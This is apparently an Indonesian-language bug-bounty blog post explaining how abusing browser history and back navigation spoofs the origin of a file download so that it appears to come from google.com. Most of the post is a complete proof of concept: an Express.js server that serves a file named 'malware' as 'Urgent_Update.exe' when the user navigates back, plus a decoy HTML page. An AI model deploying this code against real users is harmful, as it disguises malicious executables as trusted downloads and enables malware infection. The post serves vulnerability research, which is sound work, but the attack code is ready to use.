---
title: >-
  History Manipulation Enables Fake Downloads on Back Navigation (origin
  spoofing)
date: '2025-05-10T10:03:05.786Z'
slug: history-manipulation-enables-fake-downloads-on-back-navigation-origin-spoofing
tags:
  - bountytipsbrowser
coverImage: >-
  https://cdn.hashnode.com/res/hashnode/image/upload/v1746871217600/c257c062-dd3c-46b8-8c14-6228bdbb6cd5.png
---
Hai, saya ingin membagikan tips untuk menemukan kerentanan *origin spoofing* pada file download melalui teknik **History Manipulation Enables Fake Downloads on Back Navigation**.

Singkatnya seperti ini:  
Seorang pengguna akan diarahkan (redirect) ke situs terpercaya seperti [`google.com`](http://google.com). Lalu, ketika pengguna menekan tombol "Back" (navigasi kembali) untuk kembali ke situs sebelumnya, secara otomatis akan terjadi proses *download* file.

Yang menarik adalah — jika kita periksa di riwayat *download* browser, file tersebut akan terlihat seperti berasal dari [`google.com`](http://google.com) (atau situs terpercaya lainnya), padahal sebenarnya tidak. Ini bisa dianggap sebagai kerentanan yang valid karena terjadi *spoofing* pada origin download.  
  
ini source code nya dan anda bisa mencoba nya sendiri :  
node.js

```javascript
const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = 3000;
let redirect = false;
app.get('/', (req, res) => {
    redirect = true;
    res.setHeader('Cache-Control', 'no-store');
    res.redirect('/index.html');
});
app.get('/index.html', (req, res) => {
    res.setHeader('Cache-Control', 'no-store');
    if (redirect) {
        redirect = false;
        res.sendFile(path.join(__dirname, 'index.html'));
    } else {
        res.redirect('/data');
    }
});
app.get('/data', (req, res) => {
    const filePath = path.join(__dirname, 'malware');
    if (!fs.existsSync(filePath) || fs.statSync(filePath).isDirectory()) {
        return res.status(404).send('File not found');
    }
    res.setHeader('Cache-Control', 'no-store');
    res.setHeader('Content-Type', 'application/octet-stream');
    res.setHeader('Content-Disposition', 'attachment; filename=\"Urgent_Update.exe\"');
    fs.createReadStream(filePath).pipe(res);
});
app.listen(PORT, () => {
    console.log(`Server running on http://localhost:${PORT}`);
});

```

index.html

```xml
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Back</title>
</head>
<body>
  <h1>POC SITE</h1>
  <a href="https://google.com">google.com</a>
</body>
</html>
```
